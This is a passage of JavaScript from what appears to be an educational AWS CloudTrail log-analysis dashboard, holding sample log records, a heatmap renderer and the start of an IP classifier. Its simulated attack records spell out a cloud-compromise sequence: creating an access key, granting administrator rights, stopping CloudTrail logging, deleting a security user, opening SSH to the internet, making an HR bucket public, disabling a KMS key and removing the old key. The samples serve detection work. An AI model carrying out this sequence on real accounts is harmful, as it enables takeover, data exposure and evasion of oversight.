  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAIOSFODNN7EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:12:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"No", LoginTo:"https://console.aws.amazon.com/" }, eventID:"806a09ad-1234-4bc6-82eb-0cf41f8ee96f", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAIOSFODNN7EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:13:10Z", eventSource:"iam.amazonaws.com", eventName:"GetAccountPasswordPolicy", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:null, responseElements:null, eventID:"aa1b2c3d-0001-0001-0001-aabbccddeeff", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAIOSFODNN7EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:14:05Z", eventSource:"iam.amazonaws.com", eventName:"ListUsers", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:null, responseElements:null, eventID:"aa1b2c3d-0002-0002-0002-aabbccddeeff", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAIOSFODNN7EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:15:30Z", eventSource:"iam.amazonaws.com", eventName:"CreateAccessKey", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ userName:"admin-temp" }, responseElements:{ accessKey:{ accessKeyId:"AKIAI0S9DF89EXAMPLE", status:"Active" } }, eventID:"c20df987-a23d-42ef-8dcd-2d1b8ef9828d", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:16:00Z", eventSource:"iam.amazonaws.com", eventName:"AttachUserPolicy", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ userName:"admin-temp", policyArn:"arn:aws:iam::aws:policy/AdministratorAccess" }, responseElements:null, eventID:"aa1b2c3d-0003-0003-0003-aabbccddeeff", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:17:20Z", eventSource:"s3.amazonaws.com", eventName:"ListBuckets", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ Host:"s3.amazonaws.com" }, responseElements:null, eventID:"409fd8f2-1a2c-49de-8b73-90fd654ed982", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:18:10Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucketPolicy", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ bucketName:"company-financials-backup" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"e09da8cd-2f3b-489e-9cd2-c09a8fedf80e", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:19:00Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucketPolicy", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ bucketName:"company-financials-backup" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"e09da8cd-retry1-489e-9cd2-c09a8fedf80e", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:19:45Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucketPolicy", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ bucketName:"company-financials-backup" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"e09da8cd-retry2-489e-9cd2-c09a8fedf80e", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:20:30Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucket", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ bucketName:"company-public-assets" }, responseElements:null, eventID:"1a8fb9cf-2bde-410a-b36d-ff8cd87bd21c", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"Root", principalId:"111122223333", arn:"arn:aws:iam::111122223333:root", accountId:"111122223333", accessKeyId:"ASIAJI7EXAMPLEROOT" }, eventTime:"2026-06-15T08:22:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-east-1", sourceIPAddress:"91.108.4.200", userAgent:"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"No" }, eventID:"root-login-0001-0001-0001-rootlogin", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"Root", principalId:"111122223333", arn:"arn:aws:iam::111122223333:root", accountId:"111122223333", accessKeyId:"ASIAJI7EXAMPLEROOT" }, eventTime:"2026-06-15T08:23:15Z", eventSource:"iam.amazonaws.com", eventName:"DeleteUser", awsRegion:"us-east-1", sourceIPAddress:"91.108.4.200", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ userName:"sec-monitor" }, responseElements:null, eventID:"30bd9fce-a23d-49cd-ac8b-2d1bcf2dfb31", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"Root", principalId:"111122223333", arn:"arn:aws:iam::111122223333:root", accountId:"111122223333", accessKeyId:"ASIAJI7EXAMPLEROOT" }, eventTime:"2026-06-15T08:24:00Z", eventSource:"cloudtrail.amazonaws.com", eventName:"StopLogging", awsRegion:"us-east-1", sourceIPAddress:"91.108.4.200", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ name:"arn:aws:cloudtrail:us-east-1:111122223333:trail/MainTrail" }, responseElements:null, eventID:"cloudtrail-stop-0001-stop-logging-ev", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:25:00Z", eventSource:"iam.amazonaws.com", eventName:"PutUserPolicy", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5 Python/3.8.8", requestParameters:{ userName:"admin-temp", policyName:"AdminInlinePolicy" }, responseElements:null, eventID:"putuserpoolicy-0001-0001-put-inline", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:26:10Z", eventSource:"ec2.amazonaws.com", eventName:"DescribeSecurityGroups", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5", requestParameters:null, responseElements:null, eventID:"ec2-describe-sg-0001-0001-0001-ec2", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:27:00Z", eventSource:"ec2.amazonaws.com", eventName:"AuthorizeSecurityGroupIngress", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5", requestParameters:{ groupId:"sg-0a1b2c3d4e5f", ipPermissions:{ fromPort:22, toPort:22, ipProtocol:"tcp", ipRanges:"0.0.0.0/0" } }, responseElements:null, eventID:"ec2-sg-ingress-0001-0001-0001-0001", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:28:30Z", eventSource:"s3.amazonaws.com", eventName:"GetBucketAcl", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5", requestParameters:{ bucketName:"hr-sensitive-documents" }, responseElements:null, eventID:"s3-getbucketacl-0001-0001-0001-acl", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:30:00Z", eventSource:"s3.amazonaws.com", eventName:"PutBucketAcl", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5", requestParameters:{ bucketName:"hr-sensitive-documents", AccessControlPolicy:{ Grant:{ Grantee:"http://acs.amazonaws.com/groups/global/AllUsers", Permission:"READ" } } }, responseElements:null, eventID:"s3-putbucketacl-public-0001-0001-0", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:31:00Z", eventSource:"kms.amazonaws.com", eventName:"DisableKey", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5", requestParameters:{ keyId:"arn:aws:kms:us-east-1:111122223333:key/abc123" }, responseElements:null, eventID:"kms-disablekey-0001-0001-0001-key", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ456789012EXAMPLE", arn:"arn:aws:iam::111122223333:user/admin-temp", accountId:"111122223333", accessKeyId:"AKIAI0S9DF89EXAMPLE", userName:"admin-temp" }, eventTime:"2026-06-15T08:32:00Z", eventSource:"iam.amazonaws.com", eventName:"DeleteAccessKey", awsRegion:"us-east-1", sourceIPAddress:"198.51.100.45", userAgent:"aws-cli/2.4.5", requestParameters:{ userName:"admin-temp", accessKeyId:"AKIAIOSFODNN7EXAMPLE" }, responseElements:null, eventID:"iam-deleteaccesskey-covering-tracks", readOnly:false, eventType:"AwsApiCall", managementEvent:true }
];

const SAMPLE_NORMAL_RECORDS = [
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ123456789EXAMPLE", arn:"arn:aws:iam::111122223333:user/alice-dev", accountId:"111122223333", userName:"alice-dev" }, eventTime:"2026-06-15T09:05:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-west-2", sourceIPAddress:"103.45.2.19", userAgent:"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"Yes" }, eventID:"a1b2c3d4-e5f6-7a8b-9c0d-e1f2a3b4c5d6", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"AssumedRole", principalId:"AROAJ123456789EXAMPLE:alice-dev-session", arn:"arn:aws:sts::111122223333:assumed-role/developer-role/alice-dev-session", accountId:"111122223333", sessionContext:{ sessionIssuer:{ type:"Role", userName:"developer-role" } } }, eventTime:"2026-06-15T09:08:15Z", eventSource:"s3.amazonaws.com", eventName:"ListBuckets", awsRegion:"us-west-2", sourceIPAddress:"103.45.2.19", userAgent:"aws-sdk-js/3.10.0", requestParameters:{ Host:"s3.amazonaws.com" }, responseElements:null, eventID:"b2c3d4e5-f6a7-8b9c-0d1e-2f3a4b5c6d7e", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"AssumedRole", principalId:"AROAJ123456789EXAMPLE:alice-dev-session", arn:"arn:aws:sts::111122223333:assumed-role/developer-role/alice-dev-session", accountId:"111122223333", sessionContext:{ sessionIssuer:{ type:"Role", userName:"developer-role" } } }, eventTime:"2026-06-15T09:10:00Z", eventSource:"s3.amazonaws.com", eventName:"GetObject", awsRegion:"us-west-2", sourceIPAddress:"103.45.2.19", userAgent:"aws-sdk-js/3.10.0", requestParameters:{ bucketName:"dev-artifacts", key:"build/app-v2.3.zip" }, responseElements:null, eventID:"c3d4e5f6-a7b8-9c0d-1e2f-3a4b5c6d7e8f", readOnly:true, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"AssumedRole", principalId:"AROAJ123456789EXAMPLE:alice-dev-session", arn:"arn:aws:sts::111122223333:assumed-role/developer-role/alice-dev-session", accountId:"111122223333", sessionContext:{ sessionIssuer:{ type:"Role", userName:"developer-role" } } }, eventTime:"2026-06-15T09:12:44Z", eventSource:"ec2.amazonaws.com", eventName:"DescribeInstances", awsRegion:"us-west-2", sourceIPAddress:"103.45.2.19", userAgent:"aws-sdk-js/3.10.0", requestParameters:null, responseElements:null, eventID:"d4e5f6a7-b8c9-0d1e-2f3a-4b5c6d7e8f9a", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ987654321EXAMPLE", arn:"arn:aws:iam::111122223333:user/bob-security", accountId:"111122223333", userName:"bob-security" }, eventTime:"2026-06-15T09:18:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-west-2", sourceIPAddress:"204.89.23.4", userAgent:"Mozilla/5.0 (Windows NT 10.0; Win64; x64)", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"Yes" }, eventID:"e5f6a7b8-c9d0-1e2f-3a4b-5c6d7e8f9a0b", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ987654321EXAMPLE", arn:"arn:aws:iam::111122223333:user/bob-security", accountId:"111122223333", userName:"bob-security" }, eventTime:"2026-06-15T09:20:10Z", eventSource:"cloudtrail.amazonaws.com", eventName:"DescribeTrails", awsRegion:"us-west-2", sourceIPAddress:"204.89.23.4", userAgent:"aws-cli/2.1.0", requestParameters:null, responseElements:null, eventID:"f6a7b8c9-d0e1-2f3a-4b5c-6d7e8f9a0b1c", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ987654321EXAMPLE", arn:"arn:aws:iam::111122223333:user/bob-security", accountId:"111122223333", userName:"bob-security" }, eventTime:"2026-06-15T09:22:00Z", eventSource:"guardduty.amazonaws.com", eventName:"ListFindings", awsRegion:"us-west-2", sourceIPAddress:"204.89.23.4", userAgent:"aws-cli/2.1.0", requestParameters:{ detectorId:"abc1234567890def" }, responseElements:null, eventID:"a7b8c9d0-e1f2-3a4b-5c6d-7e8f9a0b1c2d", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ987654321EXAMPLE", arn:"arn:aws:iam::111122223333:user/bob-security", accountId:"111122223333", userName:"bob-security" }, eventTime:"2026-06-15T09:25:00Z", eventSource:"iam.amazonaws.com", eventName:"GetAccountSummary", awsRegion:"us-west-2", sourceIPAddress:"204.89.23.4", userAgent:"aws-cli/2.1.0", requestParameters:null, responseElements:null, eventID:"b8c9d0e1-f2a3-4b5c-6d7e-8f9a0b1c2d3e", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"AssumedRole", principalId:"AROAJ123456789EXAMPLE:alice-dev-session", arn:"arn:aws:sts::111122223333:assumed-role/developer-role/alice-dev-session", accountId:"111122223333", sessionContext:{ sessionIssuer:{ type:"Role", userName:"developer-role" } } }, eventTime:"2026-06-15T09:30:00Z", eventSource:"lambda.amazonaws.com", eventName:"InvokeFunction", awsRegion:"us-west-2", sourceIPAddress:"103.45.2.19", userAgent:"aws-sdk-js/3.10.0", requestParameters:{ functionName:"data-processor-v3", invocationType:"RequestResponse" }, responseElements:{ statusCode:200 }, eventID:"c9d0e1f2-a3b4-5c6d-7e8f-9a0b1c2d3e4f", readOnly:false, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJFFF555000EXAMPLE", arn:"arn:aws:iam::111122223333:user/charlie-devops", accountId:"111122223333", userName:"charlie-devops" }, eventTime:"2026-06-15T09:35:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-east-1", sourceIPAddress:"10.0.1.55", userAgent:"Mozilla/5.0 (X11; Ubuntu; Linux x86_64)", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"Yes" }, eventID:"d0e1f2a3-b4c5-6d7e-8f9a-0b1c2d3e4f5a", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJFFF555000EXAMPLE", arn:"arn:aws:iam::111122223333:user/charlie-devops", accountId:"111122223333", userName:"charlie-devops" }, eventTime:"2026-06-15T09:38:20Z", eventSource:"cloudformation.amazonaws.com", eventName:"DescribeStacks", awsRegion:"us-east-1", sourceIPAddress:"10.0.1.55", userAgent:"aws-cli/2.5.0", requestParameters:null, responseElements:null, eventID:"e1f2a3b4-c5d6-7e8f-9a0b-1c2d3e4f5a6b", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJFFF555000EXAMPLE", arn:"arn:aws:iam::111122223333:user/charlie-devops", accountId:"111122223333", userName:"charlie-devops" }, eventTime:"2026-06-15T09:42:00Z", eventSource:"rds.amazonaws.com", eventName:"DescribeDBInstances", awsRegion:"us-east-1", sourceIPAddress:"10.0.1.55", userAgent:"aws-cli/2.5.0", requestParameters:null, responseElements:null, eventID:"f2a3b4c5-d6e7-8f9a-0b1c-2d3e4f5a6b7c", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJFFF555000EXAMPLE", arn:"arn:aws:iam::111122223333:user/charlie-devops", accountId:"111122223333", userName:"charlie-devops" }, eventTime:"2026-06-15T09:50:00Z", eventSource:"s3.amazonaws.com", eventName:"PutObject", awsRegion:"us-east-1", sourceIPAddress:"10.0.1.55", userAgent:"aws-sdk-js/3.10.0", requestParameters:{ bucketName:"ci-cd-artifacts", key:"deploy/2026-06-15/release.tar.gz" }, responseElements:null, eventID:"a3b4c5d6-e7f8-9a0b-1c2d-3e4f5a6b7c8d", readOnly:false, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJ987654321EXAMPLE", arn:"arn:aws:iam::111122223333:user/bob-security", accountId:"111122223333", userName:"bob-security" }, eventTime:"2026-06-15T10:00:00Z", eventSource:"securityhub.amazonaws.com", eventName:"GetFindings", awsRegion:"us-west-2", sourceIPAddress:"204.89.23.4", userAgent:"aws-cli/2.1.0", requestParameters:{ Filters:{} }, responseElements:null, eventID:"b4c5d6e7-f8a9-0b1c-2d3e-4f5a6b7c8d9e", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"AssumedRole", principalId:"AROAJ123456789EXAMPLE:alice-dev-session", arn:"arn:aws:sts::111122223333:assumed-role/developer-role/alice-dev-session", accountId:"111122223333", sessionContext:{ sessionIssuer:{ type:"Role", userName:"developer-role" } } }, eventTime:"2026-06-15T10:10:00Z", eventSource:"logs.amazonaws.com", eventName:"DescribeLogGroups", awsRegion:"us-west-2", sourceIPAddress:"103.45.2.19", userAgent:"aws-sdk-js/3.10.0", requestParameters:null, responseElements:null, eventID:"c5d6e7f8-a9b0-1c2d-3e4f-5a6b7c8d9e0f", readOnly:true, eventType:"AwsApiCall", managementEvent:true }
];

// Load a built-in sample dataset   —   no fetch/network required
// FIX: Match by filename pattern, not a hardcoded "attack" key that never matched
function loadSampleFile(sampleKey, fileName) {
    let records;
    if (sampleKey === "attack" || sampleKey.includes("cloudtrail_log")) {
        records = SAMPLE_ATTACK_RECORDS;
    } else {
        records = SAMPLE_NORMAL_RECORDS;
    }
    stageLogsForAnalysis(records, fileName);
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// ACTIVITY HEATMAP  (Hour-of-Day  Ã —   Day-of-Week grid)
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function drawActivityHeatmap(logs) {
    const container = document.getElementById("heatmapContainer");
    if (!container) return;
    container.innerHTML = "";

    if (!logs || logs.length === 0) {
        container.innerHTML = `<p style="color:var(--text-secondary); font-size:12px; padding:20px 0;">No data to display.</p>`;
        return;
    }

    // Group counts by YYYY-MM-DD date and hour
    const dateMap = {}; // dateStr -> array of 24 hours
    
    logs.forEach(log => {
        const d = new Date(log.eventTime);
        if (isNaN(d)) return;
        
        // Extract UTC Date string (YYYY-MM-DD)
        const dateStr = d.toISOString().split("T")[0];
        if (!dateMap[dateStr]) {
            dateMap[dateStr] = new Array(24).fill(0);
        }
        dateMap[dateStr][d.getUTCHours()]++;
    });

    const dateKeys = Object.keys(dateMap).sort(); // Sort chronologically

    if (dateKeys.length === 0) {
        container.innerHTML = `<p style="color:var(--text-secondary); font-size:12px; padding:20px 0;">No valid UTC log timestamps found.</p>`;
        return;
    }

    // Find the max count for scaling colors
    let maxVal = 1;
    dateKeys.forEach(dateStr => {
        const rowMax = Math.max(...dateMap[dateStr]);
        if (rowMax > maxVal) maxVal = rowMax;
    });

    function cellColor(count) {
        if (count === 0) return null;
        const intensity = count / maxVal;
        if (intensity <= 0.2) return "hsl(220, 55%, 75%)";
        if (intensity <= 0.4) return "hsl(220, 64%, 64%)";
        if (intensity <= 0.6) return "hsl(220, 73%, 52%)";
        if (intensity <= 0.8) return "hsl(220, 81%, 41%)";
        return "hsl(220, 90%, 30%)";
    }

    const wrap = document.createElement("div");
    wrap.className = "heatmap-wrap";

    // Y-axis labels (specific dates)
    const yLabels = document.createElement("div");
    yLabels.className = "heatmap-y-labels";
    
    const daysShort = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"];
    const monthsShort = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];

    dateKeys.forEach(dateStr => {
        const dObj = new Date(dateStr + "T00:00:00Z"); // Force UTC
        const label = `${daysShort[dObj.getUTCDay()]}, ${monthsShort[dObj.getUTCMonth()]} ${dObj.getUTCDate()}`;

        const lbl = document.createElement("div");
        lbl.className = "heatmap-y-label";
        lbl.textContent = label;
        lbl.style.whiteSpace = "nowrap";
        yLabels.appendChild(lbl);
    });

    // Main area
    const main = document.createElement("div");
    main.className = "heatmap-main";

    // X-axis labels (hours)
    const xRow = document.createElement("div");
    xRow.className = "heatmap-x-labels";
    for (let h = 0; h < 24; h++) {
        const lbl = document.createElement("div");
        lbl.className = "heatmap-x-label";
        lbl.textContent = h % 3 === 0 ? `${String(h).padStart(2,"0")}h` : "";
        xRow.appendChild(lbl);
    }
    main.appendChild(xRow);

    // Heatmap rows
    dateKeys.forEach(dateStr => {
        const row = document.createElement("div");
        row.className = "heatmap-row";
        
        const dObj = new Date(dateStr + "T00:00:00Z");
        const dateLabel = `${daysShort[dObj.getUTCDay()]}, ${monthsShort[dObj.getUTCMonth()]} ${dObj.getUTCDate()}`;

        for (let hi = 0; hi < 24; hi++) {
            const count = dateMap[dateStr][hi];
            const cell = document.createElement("div");
            cell.className = "heatmap-cell";
            cell.setAttribute("data-count", count);
            if (count > 0) {
                cell.style.backgroundColor = cellColor(count);
            }
            cell.title = `${dateLabel} ${String(hi).padStart(2,"0")}:00 UTC   —   ${count} event${count !== 1 ? "s" : ""}`;
            
            if (count > 0) {
                cell.addEventListener("click", () => {
                    const searchEl = document.getElementById("search");
                    searchEl.value = "";
                    
                    // Filter logs to match this specific UTC date and hour
                    const filtered = logsData.filter(log => {
                        const d = new Date(log.eventTime);
                        if (isNaN(d)) return false;
                        const logDateStr = d.toISOString().split("T")[0];
                        return logDateStr === dateStr && d.getUTCHours() === hi;
                    });
                    
                    drawLogsTable(filtered);
                    
                    // Update active filter pill to all to ensure search text matches
                    const allPill = document.querySelector(".filter-pill[data-filter='all']");
                    if (allPill) {
                        document.querySelectorAll(".filter-pill").forEach(p => p.classList.remove("active"));
                        allPill.classList.add("active");
                    }
                    
                    document.getElementById("investigation").scrollIntoView({ behavior: "smooth", block: "start" });
                });
            }
            row.appendChild(cell);
        }
        main.appendChild(row);
    });

    wrap.appendChild(yLabels);
    wrap.appendChild(main);
    container.appendChild(wrap);
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// IP GEOLOCATION ANALYSIS TABLE
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

// Simple deterministic IP-to-region classifier for educational purposes
function estimateIpRegion(ipVal) {
    const ip = String(ipVal || "").trim();
    if (!ip || ip === "unknown" || ip.startsWith("10.") || ip.startsWith("192.168.") || ip.startsWith("172.")) {
